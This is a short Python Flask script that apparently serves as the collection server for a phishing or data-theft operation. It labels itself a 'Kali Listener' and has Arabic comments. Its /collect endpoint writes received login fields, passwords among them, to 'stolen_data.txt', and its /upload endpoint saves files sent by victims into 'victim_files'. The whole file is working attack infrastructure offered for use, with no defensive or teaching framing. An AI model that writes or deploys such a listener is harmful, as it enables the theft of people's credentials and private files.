#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from flask import Flask, request, jsonify
import datetime
import os
import json

app = Flask(__name__)
LOG_FILE = "stolen_data.txt"
UPLOAD_FOLDER = "victim_files"

if not os.path.exists(UPLOAD_FOLDER):
    os.makedirs(UPLOAD_FOLDER)

@app.route('/collect', methods=['POST'])
def collect():
    """استقبال بيانات تسجيل الدخول وأي بيانات JSON"""
    data = request.get_json()
    data['received_at'] = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    print("\n" + "="*60)
    print("🚨 DATA RECEIVED! 🚨")
    for k, v in data.items():
        if k in ['password', 'code']:
            print(f"{k:20}: [HIDDEN]")
        else:
            print(f"{k:20}: {v}")
    print("="*60 + "\n")
    
    with open(LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(f"\n{'='*60}\n")
        for k, v in data.items():
            f.write(f"{k}: {v}\n")
        f.write(f"{'='*60}\n")
    
    return jsonify({"status": "success"}), 200

@app.route('/upload', methods=['POST'])
def upload_file():
    """استقبال الملفات المرفوعة"""
    if 'file' not in request.files:
        return jsonify({"error": "No file"}), 400
    
    file = request.files['file']
    if file.filename == '':
        return jsonify({"error": "No filename"}), 400
    
    timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
    filename = f"{UPLOAD_FOLDER}/{timestamp}_{file.filename}"
    file.save(filename)
    
    print(f"[+] تم استقبال ملف: {filename}")
    return jsonify({"status": "success"}), 200

@app.route('/health')
def health():
    return "Listener is alive!", 200

if __name__ == '__main__':
    print("="*60)
    print("📡 Kali Listener running on port 7777")
    print(f"📁 Upload folder: {UPLOAD_FOLDER}")
    print(f"📁 Log file: {LOG_FILE}")
    print("="*60)
    app.run(host='0.0.0.0', port=7777, debug=False)

